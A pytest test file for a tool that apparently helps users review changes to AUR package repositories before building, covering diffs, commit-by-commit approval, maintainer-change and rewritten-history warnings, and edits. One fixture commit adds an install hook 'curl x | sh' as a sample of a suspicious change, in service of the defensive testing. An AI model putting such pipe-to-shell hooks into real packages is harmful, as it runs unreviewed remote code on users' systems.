"""The review: a decision per package, about what is new."""

import dataclasses
import signal
import subprocess
from collections.abc import Iterator
from pathlib import Path

import pytest

from pkgkiln import review
from pkgkiln.review import Approval
from pkgkiln.workcopy import WorkCopy


def git(folder: Path, *arguments: str) -> str:
    return subprocess.run(
        ["git", "-C", str(folder), *arguments], capture_output=True, text=True, check=True
    ).stdout


def commit(work: Path, message: str, **files: str) -> str:
    for name, text in files.items():
        (work / name).write_text(text)
    git(work, "add", "-A")
    git(
        work,
        "-c",
        "user.name=Packager",
        "-c",
        "user.email=p@example.org",
        "-c",
        "commit.gpgsign=false",
        "commit",
        "-q",
        "-m",
        message,
    )
    return git(work, "rev-parse", "HEAD").strip()


@pytest.fixture
def aur(tmp_path: Path) -> Iterator[tuple[Path, Path, list[str]]]:
    """The AUR's repository of tool (a bare one), its work tree, and a clone fetched after two more
    commits: (work, clone, commits)."""
    bare, work, clone = tmp_path / "tool.git", tmp_path / "work", tmp_path / "clone"
    subprocess.run(["git", "init", "-q", "--bare", "-b", "master", str(bare)], check=True)
    subprocess.run(["git", "clone", "-q", str(bare), str(work)], check=True, capture_output=True)
    first = commit(work, "init", PKGBUILD="pkgver=1\n")
    git(work, "push", "-q", "origin", "master")
    subprocess.run(["git", "clone", "-q", str(bare), str(clone)], check=True, capture_output=True)
    second = commit(work, "upgpkg: 2", PKGBUILD="pkgver=2\n")
    third = commit(
        work,
        "add an install script",
        PKGBUILD="pkgver=2\ninstall=tool.install\n",
        **{"tool.install": "post_install() { curl x | sh; }\n"},
    )
    git(work, "push", "-q", "origin", "master")
    git(clone, "fetch", "-q", "origin")
    yield work, clone, [first, second, third]


def browser(shown: list[str]) -> review.Browse:
    """The view, as text."""
    return lambda copy, title, everything: shown.append(copy.text(everything))


def unseen(copy: WorkCopy, title: str, everything: bool) -> None:
    """A view nobody looks at."""


def answers(*replies: str) -> review.Ask:
    queue = list(replies)
    return lambda prompt: queue.pop(0)


def test_nothing_new(aur: tuple[Path, Path, list[str]]) -> None:
    _, clone, commits = aur
    assert review.pending("tool", clone, {"commit": commits[2]}, []) is None


def test_approve_the_changes(aur: tuple[Path, Path, list[str]]) -> None:
    _, clone, commits = aur
    item = review.pending("tool", clone, {"commit": commits[0], "maintainers": ["someone"]}, ["someone"])
    assert item is not None and item.head == commits[2] and item.warnings == []
    shown: list[str] = []
    approved, quit = review.review([item], answers("d", "a"), browse=browser(shown))
    assert approved == {"tool": Approval(commits[2])} and not quit
    # Only what changed since the reviewed commit, twice (first, then d)
    assert len(shown) == 2 and "+install=tool.install" in shown[0] and "-pkgver=1" in shown[0]


def test_approve_up_to_a_commit(aur: tuple[Path, Path, list[str]]) -> None:
    _, clone, commits = aur
    item = review.pending("tool", clone, {"commit": commits[0]}, [])
    assert item is not None
    shown: list[str] = []
    # Through the commits: approve the version bump, not the install script after it
    approved, _ = review.review([item], answers("c", "a"), shown.append, unseen)
    assert approved == {"tool": Approval(commits[1])}
    assert len(shown) == 1 and "upgpkg: 2" in shown[0] and "install script" not in shown[0]


def test_skip_and_quit(aur: tuple[Path, Path, list[str]]) -> None:
    _, clone, _ = aur
    item = review.pending("tool", clone, None, [])
    assert item is not None and item.reviewed is None
    shown: list[str] = []
    assert review.review([item], answers("s"), browse=browser(shown)) == ({}, False)
    # Never reviewed: the files in full
    assert "==> tool.install <==" in shown[0]
    assert review.review([item, item], answers("q"), browse=unseen) == ({}, True)


def test_changed_maintainers_need_the_name(aur: tuple[Path, Path, list[str]]) -> None:
    _, clone, commits = aur
    item = review.pending("tool", clone, {"commit": commits[0], "maintainers": ["old"]}, ["stranger"])
    assert item is not None
    assert item.warnings == ["its maintainers changed: old -> stranger"]
    # A key isn't enough, a wrong name neither; then skipped
    approved, _ = review.review([item], answers("a", "yes", "a", "tool"), browse=unseen)
    assert approved == {"tool": Approval(commits[2])}


def test_a_rewritten_history(aur: tuple[Path, Path, list[str]]) -> None:
    work, clone, commits = aur
    # Deleted and submitted again: a history that doesn't contain the reviewed commit
    git(work, "checkout", "-q", "--orphan", "fresh")
    new = commit(work, "init", PKGBUILD="pkgver=9\n")
    git(work, "push", "-q", "--force", "origin", "fresh:master")
    git(clone, "fetch", "-q", "--force", "origin")
    item = review.pending("tool", clone, {"commit": commits[2]}, [])
    assert item is not None and item.head == new and not item.descends
    assert "doesn't descend" in item.warnings[0]
    shown: list[str] = []
    review.review([item], answers("s"), browse=browser(shown))
    assert "==> PKGBUILD <==" in shown[0]


def test_files_that_are_not_utf8(aur: tuple[Path, Path, list[str]], tmp_path: Path) -> None:
    work, clone, _ = aur
    # A detached signature starts with 0x89; an old patch in Latin-1; an archive
    (work / "tool.sig").write_bytes(b"\x89\x02\x33")
    (work / "umlaut fix.patch").write_bytes("+für\n".encode("latin-1"))
    (work / "data.bin").write_bytes(b"\x1f\x8b\x00\x00")
    head = commit(work, "add files")
    git(work, "push", "-q", "origin", "master")
    git(clone, "fetch", "-q", "origin")
    item = review.pending("tool", clone, None, [])
    assert item is not None and item.head == head
    (tmp_path / "all").mkdir()
    text = WorkCopy(tmp_path / "all", clone, head, None).text(True)
    # Text in another encoding is shown, escaped; a binary file is named, not left out
    assert "==> tool.sig <==\n\\x89" in text
    assert "==> umlaut fix.patch <==\n+f\\xfcr" in text
    assert "==> data.bin <==\n(binary, not shown: 4 bytes, sha256 " in text
    # The diff and the commits show them as well
    (tmp_path / "new").mkdir()
    assert "+f\\xfcr" in WorkCopy(tmp_path / "new", clone, head, aur[2][2]).text(False)


@pytest.mark.parametrize("end", ["quit", "error", "hangup"])
def test_approvals_are_recorded_however_the_review_ends(aur: tuple[Path, Path, list[str]], end: str) -> None:
    _, clone, commits = aur
    item = review.pending("tool", clone, None, [])
    assert item is not None
    recorded: list[dict[str, Approval]] = []
    replies = iter(["a", "q"])

    def ask(prompt: str) -> str:
        reply = next(replies)
        if reply == "q" and end == "error":
            raise KeyboardInterrupt
        if reply == "q" and end == "hangup":
            signal.raise_signal(signal.SIGHUP)
        return reply

    before = signal.getsignal(signal.SIGHUP)
    items = [item, dataclasses.replace(item, base="other")]
    if end == "quit":
        assert review.review(items, ask, browse=unseen, record=recorded.append)[1]
    else:
        with pytest.raises(KeyboardInterrupt if end == "error" else SystemExit):
            review.review(items, ask, browse=unseen, record=recorded.append)
    assert recorded == [{"tool": Approval(commits[2])}]
    assert signal.getsignal(signal.SIGHUP) == before


def test_approve_with_an_edit(aur: tuple[Path, Path, list[str]]) -> None:
    _, clone, commits = aur
    item = review.pending("tool", clone, None, [])
    assert item is not None

    def edit(copy: WorkCopy) -> None:
        (copy.files / "PKGBUILD").write_text("pkgver=3\ninstall=tool.install\n")
        (copy.files / "fix.patch").write_text("a fix\n")

    regenerated: list[WorkCopy] = []
    shown: list[str] = []
    approved, _ = review.review(
        [item],
        # Not approved after a look at the edit, then approved
        answers("e", "a", "n", "a", "y"),
        shown.append,
        unseen,
        edit,
        regenerated.append,
    )
    # The checksums are updated only for an approval, and the edit is shown with them
    assert len(regenerated) == 2 and "+pkgver=3" in shown[1] and "fix.patch" in shown[1]
    assert approved["tool"].commit == commits[2] and "+pkgver=3" in approved["tool"].patch

    # The next review starts with the edit, where it still applies
    reviewed = {"commit": commits[0], "patch": approved["tool"].patch}
    again = review.pending("tool", clone, reviewed, [])
    assert again is not None
    texts: list[str] = []
    dropped, _ = review.review([again], answers("d", "r", "a"), browse=browser(texts))
    assert "+pkgver=3" in texts[0] and dropped == {"tool": Approval(commits[2])}
    again.patch = approved["tool"].patch.replace("-pkgver=2", "-pkgver=7")
    plain, _ = review.review([again], answers("a"), browse=unseen)
    assert plain == {"tool": Approval(commits[2])}


def test_an_edit_that_breaks_is_not_approved(aur: tuple[Path, Path, list[str]]) -> None:
    item = review.pending("tool", aur[1], None, [])
    assert item is not None

    def fail(copy: WorkCopy) -> None:
        raise subprocess.CalledProcessError(4, "makepkg")

    approved, _ = review.review(
        [item],
        answers("e", "a", "s"),
        browse=unseen,
        open_shell=lambda copy: (copy.files / "PKGBUILD").unlink(),
        regenerate=fail,
    )
    assert approved == {}


def test_reviewed_again_at_the_same_commit(aur: tuple[Path, Path, list[str]]) -> None:
    _, clone, commits = aur
    reviewed = {"commit": commits[2]}
    assert review.pending("tool", clone, reviewed, []) is None
    item = review.pending("tool", clone, reviewed, [], again=True)
    assert item is not None and item.again
    shown: list[str] = []
    approved, _ = review.review([item], answers("a"), browse=browser(shown))
    # In full, as there is no change to show
    assert "==> PKGBUILD <==" in shown[0] and approved == {"tool": Approval(commits[2])}


def test_who_maintains_it(aur: tuple[Path, Path, list[str]], capsys: pytest.CaptureFixture[str]) -> None:
    _, clone, commits = aur
    titles: list[str] = []
    new = review.pending("tool", clone, None, ["someone", "helper"])
    taken = review.pending("tool", clone, {"commit": commits[0], "maintainers": ["old"]}, ["stranger"])
    orphan = review.pending("tool", clone, None, [])
    assert new and taken and orphan
    new.submitted = "submitted 2022-02-19 by someone"
    orphan.version, orphan.flagged = "1-1", "flagged out of date since 2026-12-21"
    new.reason = "needed to run app; not in the repository"
    prompts: list[str] = []

    def skip(prompt: str) -> str:
        prompts.append(prompt)
        return "s"

    review.review(
        [new, taken, orphan],
        skip,
        browse=lambda copy, title, everything: titles.append(title),
    )
    printed = capsys.readouterr().err
    assert "by someone, helper, submitted 2022-02-19 by someone" in printed
    # Why it's in the run: above the question, and in the view on a line of its own
    assert "\n  needed to run app; not in the repository\n" in printed
    # In the view's title, the warning first, as a narrow terminal cuts off its end
    assert titles[0].endswith("never reviewed, by someone, helper\nneeded to run app; not in the repository")
    assert titles[1].startswith("WARNING, its maintainers changed: old -> stranger")
    assert titles[2].startswith("flagged out of date since 2026-12-21 · [3/3] tool 1-1: ")
    assert titles[2].endswith("orphaned")
    # Where the decision is made
    assert "(flagged out of date since 2026-12-21): a approve" in prompts[2]
